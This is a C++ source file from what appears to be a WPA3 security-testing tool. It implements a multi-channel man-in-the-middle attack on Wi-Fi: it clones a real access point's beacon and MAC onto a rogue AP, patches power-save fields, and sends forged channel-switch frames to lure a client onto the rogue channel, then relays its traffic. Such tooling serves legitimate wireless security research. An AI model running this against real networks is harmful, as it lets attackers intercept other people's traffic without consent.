#include "attacks/mc_mitm/mc_mitm.h"
#include <algorithm>
#include <chrono>
#include <utility>
#include "attacks/DoS_hard/dos_helpers.h"
#include "attacks/DoS_soft/channel_switch/channel_switch.h"
#include "attacks/mc_mitm/wifi_util.h"
#include "logger/error_log.h"
#include "logger/log.h"
#include "net_parser/byte_order.h"
#include "net_parser/dot11/ie.h"
#include "net_parser/dot11/mgmt.h"
#include "net_parser/radiotap_defs.h"
#include "scan/active/scan_AP.h"
#include "system/hw_capabilities.h"
namespace wpa3_tester {
using namespace std;
using namespace chrono;

namespace {

void patch_tim_bitmap(frame_raw_t &frame) {
	if(frame.size() < sizeof(dot11::MgmtHdr) + sizeof(dot11::BeaconFixed)) return;
	for(size_t i = sizeof(dot11::MgmtHdr) + sizeof(dot11::BeaconFixed);
		i + dot11::IE_HDR_SIZE <= frame.size();) {
		const uint8_t tag = frame[i];
		const uint8_t len = frame[i + 1];
		if(tag == static_cast<uint8_t>(dot11::IE_TIM) && len >= 4) {
			fill(frame.begin() + static_cast<ptrdiff_t>(i + dot11::IE_HDR_SIZE + 3),
				frame.begin() + static_cast<ptrdiff_t>(i + dot11::IE_HDR_SIZE + len),
				uint8_t{0xFF});
		}
		if(i + dot11::IE_HDR_SIZE + len > frame.size()) break;
		i += dot11::IE_HDR_SIZE + len;
	}
}

// Clear APSD/U-APSD bits on a raw 802.11 beacon frame.
void patch_apsd(frame_raw_t &frame) {
	if(frame.size() < sizeof(dot11::MgmtHdr) + sizeof(dot11::BeaconFixed)) return;
	const size_t caps_off = sizeof(dot11::MgmtHdr) + offsetof(dot11::BeaconFixed, capabilities);
	const uint16_t caps = byte_order::load_le<uint16_t>(frame, caps_off);
	byte_order::store_le<uint16_t>(frame, caps_off,
		static_cast<uint16_t>(caps & ~static_cast<uint16_t>(dot11::CAP_APSD)));
	for(size_t i = sizeof(dot11::MgmtHdr) + sizeof(dot11::BeaconFixed);
		i + dot11::IE_HDR_SIZE <= frame.size();) {
		const uint8_t tag = frame[i];
		const uint8_t len = frame[i + 1];
		if(i + dot11::IE_HDR_SIZE + len > frame.size()) break;
		uint8_t *data = frame.data() + i + dot11::IE_HDR_SIZE;
		if(tag == static_cast<uint8_t>(dot11::IE_QOS_CAPABILITY) && len >= 1) {
			data[0] &= static_cast<uint8_t>(~dot11::QOS_INFO_UAPSD_AC_MASK);
		} else if(tag == static_cast<uint8_t>(dot11::IE_VENDOR_SPECIFIC) && len >= dot11::WME_MIN_LEN) {
			if(std::equal(dot11::WME_OUI_TYPE.begin(), dot11::WME_OUI_TYPE.end(), data) &&
				data[4] == dot11::WME_SUBTYPE_PARAM) {
				data[dot11::WME_QOS_INFO_OFF] &=
					static_cast<uint8_t>(~(dot11::QOS_INFO_UAPSD_AC_MASK | 0x80u));
			}
		}
		i += dot11::IE_HDR_SIZE + len;
	}
}

}

McMitm::McMitm(ActorPtr rogue_sta, ActorPtr rogue_ap, const ActorPtr &sta, ActorPtr ap,
	const optional<filesystem::path> &run_folder, const bool only_to_mitm):
	rogue_sta(std::move(rogue_sta)),
	rogue_ap(std::move(rogue_ap)),
	sta(sta),
	ap(std::move(ap)),
	only_to_mitm(only_to_mitm),
	client_state(
		sta.get(SK::mac), run_folder ? optional{ run_folder.value() / "observer" / "client_state" } : nullopt) {
	// save because it will be changes for beacon scan
	this->netconfig.real_channel  = this->rogue_sta->get_channel();
	this->netconfig.rogue_channel = this->rogue_ap->get_channel();
	if(run_folder) {
		create_public_dirs(run_folder.value() / "observer" / "client_state");
	}
}
McMitm::~McMitm() { stop(); }
void McMitm::setup_real_AP_RSN_frames(int beacon_timeout_sec) {
	rogue_sta->set_iface_up();
	rogue_sta->set_channel(netconfig.real_channel);
	// get real AP beacon
	log(LogLevel::DEBUG, "Scanning beacon for {} seconds", beacon_timeout_sec);
	beacon_raw_ = scan::RSN_scan(rogue_sta.get(SK::iface),
		beacon_timeout_sec,
		ap.get(SK::permanent_mac),
		std::nullopt,
		rogue_sta[SK::netns]);
	if(beacon_raw_.empty())
		throw run_err("No beacon received of network \"{}\".",
			ap.get(SK::ssid));
	const bool has_rt = beacon_raw_.size() >= radiotap::RT_HDR_SIZE &&
		beacon_raw_[0] == radiotap::VERSION;
	const uint16_t rt_len = has_rt ? radiotap::get_rt_len(beacon_raw_) : 0;
	if(has_rt && (rt_len < radiotap::RT_HDR_SIZE || rt_len > beacon_raw_.size()))
		throw run_err("RSN_scan: invalid RadioTap header");
	const size_t hdr_off = has_rt ? rt_len : 0;
	if(beacon_raw_.size() < hdr_off + sizeof(dot11::MgmtHdr) + sizeof(dot11::BeaconFixed))
		throw run_err("RSN_scan: frame too short for beacon");
	const auto *bh = reinterpret_cast<const dot11::MgmtHdr *>(beacon_raw_.data() + hdr_off);
	if(bh->type() != dot11::TYPE_MGMT || bh->subtype() != dot11::MGMT_BEACON)
		throw run_err("RSN_scan: frame is not a beacon");
	beacon.assign(beacon_raw_.begin() + static_cast<ptrdiff_t>(hdr_off), beacon_raw_.end());
	log(LogLevel::INFO,
		"Monitor mode: using {} on real channel and {} on rogue channel.",
		rogue_sta.get(SK::iface),
		rogue_ap.get(SK::iface));
	// get a probe response for fast replying
	patch_ds_param_in_frame(beacon, netconfig.rogue_channel.ch_num);
	probe_resp = beacon_to_probe_resp(beacon_raw_, netconfig.rogue_channel);
	patch_tim_bitmap(beacon);
	patch_apsd(beacon);
	log(LogLevel::INFO, "Target network {} detected on channel {}", ap.get(SK::mac), netconfig.real_channel.ch_num);
}
const string nic_client_ap = AP_IFACE_PREFIX + "client_ack";
void McMitm::run(RunStatus &rs, const int timeout_sec) {
	const auto &att_cfg = rs.config().at("attack_config");
	const int beacon_interval_ms = att_cfg.at("beacon_interval_ms");
	const bool prefer_active = att_cfg.at("prefer_active");
	log(LogLevel::INFO,
		"Note: keep >1 meter between interfaces. Else packet delivery is unreliable & target may disconnect");
	setup_real_AP_RSN_frames(att_cfg.at("beacon_timeout_sec"));
	log(LogLevel::INFO,
		"Will use {} to create rogue AP on channel {}",
		rogue_ap->get_mon_iface(),
		netconfig.rogue_channel.ch_num);
	setup_ack_iface(rs, rogue_sta, client_state.get_mac(),
		netconfig.real_channel, prefer_active, nic_client_ap, beacon_raw_);
	const string bpf = "not (type ctl subtype ack) and"
	" (ether host " + ap.get(SK::permanent_mac) + " or ether host " + sta.get(SK::permanent_mac) + " or"
	" ether host " + rogue_sta.get(SK::permanent_mac) + " or ether host " + rogue_ap.get(SK::permanent_mac) + ")";
	sock_real = make_unique<MonitorSocket>(rogue_sta.get(SK::iface), rogue_sta[SK::netns]);
	sock_real->set_filter(bpf);
	// set up the rogue AP and interfaces
	log(LogLevel::INFO, "Setting MAC address of {} to {}", rogue_ap->get_ap_iface(), ap.get(SK::mac));
	rogue_ap->set_iface_up();
	rogue_ap->set_mac_address(ap.get(SK::mac));
	// rogue AP  ACK  AP(rogue) -> back to client
	start_ap(rs, rogue_ap->get_ap_iface(), rogue_ap, netconfig.rogue_channel, beacon_raw_, ap.get(SK::mac));
	sock_rogue = make_unique<MonitorSocket>(rogue_ap.get(SK::iface), rogue_ap[SK::netns]);
	sock_rogue->set_filter(bpf);
	rs.start_observers(ObserverRunPolicy::SKIP);
	auto next_beacon = steady_clock::now();
	const auto start_time = steady_clock::now();
	const uint64_t beacon_ts0 = dot11::get_beacon_timestamp(beacon);
	csa_frames = CSA_attack::get_CSA_frames(ap.get(SK::mac), netconfig.real_channel, netconfig.rogue_channel, &beacon_raw_, sta.get(SK::mac));
	csa_ap_tsf0 = beacon_ts0;
	csa_capture_time = start_time;
	while(!stop_mitm) {
		if(timeout_sec > 0 && steady_clock::now() > start_time + seconds(timeout_sec)) {
			log(LogLevel::INFO, "McMitm timeout reached, stopping.");
			break;
		}
		// wait up to 100ms for data on either socket - mirrors Python select(..., 0.1)
		const int fd_real = pcap_get_selectable_fd(sock_real->get_pcap_handle());
		const int fd_rogue = pcap_get_selectable_fd(sock_rogue->get_pcap_handle());
		if(fd_real < 0 || fd_rogue < 0)
			log(LogLevel::ERROR, "pcap_get_selectable_fd failed: fd_real={} fd_rogue={}", fd_real, fd_rogue);
		fd_set read_fds;
		FD_ZERO(&read_fds);
		FD_SET(fd_real, &read_fds);
		FD_SET(fd_rogue, &read_fds);
		timeval tv{ 0, 100'000 }; // 100ms
		select(max(fd_real, fd_rogue) + 1, &read_fds, nullptr, nullptr, &tv);
		if(FD_ISSET(fd_real, &read_fds)) {
			while(auto recv_res = sock_real->recv()) handle_rx_real_chan(recv_res.raw);
		}
		if(FD_ISSET(fd_rogue, &read_fds)) {
			while(auto recv_res = sock_rogue->recv()) handle_rx_rogue_chan(recv_res.raw);
		}
		if(next_beacon <= steady_clock::now()) {
			dot11::set_beacon_timestamp(beacon, beacon_ts0 + static_cast<uint64_t>(
				duration_cast<microseconds>(steady_clock::now() - start_time).count()));
			send_to_rogue(beacon);
			const bool client_associated = client_state.get_state() >= ClientState::GotMitm;
			if(!client_associated) {
				const bool custom = hooks && hooks->send_periodic_beacon(*this);
				if(!custom) {
					CSA_attack::update_time_CSA_frames(csa_frames, csa_ap_tsf0, csa_capture_time);
					for(auto &csa_frame : csa_frames) {
						send_to_real(csa_frame);
					}
				}
			}
			next_beacon += milliseconds(beacon_interval_ms);
		}
	}
}
void McMitm::stop() {
	log(LogLevel::INFO, "Cleaning up MitM...");
	sock_real.reset();
	sock_rogue.reset();
	stop_ap(nic_client_ap, rogue_sta[SK::netns]);
	stop_ap(rogue_ap->get_ap_iface(), rogue_ap[SK::netns]);
}
}
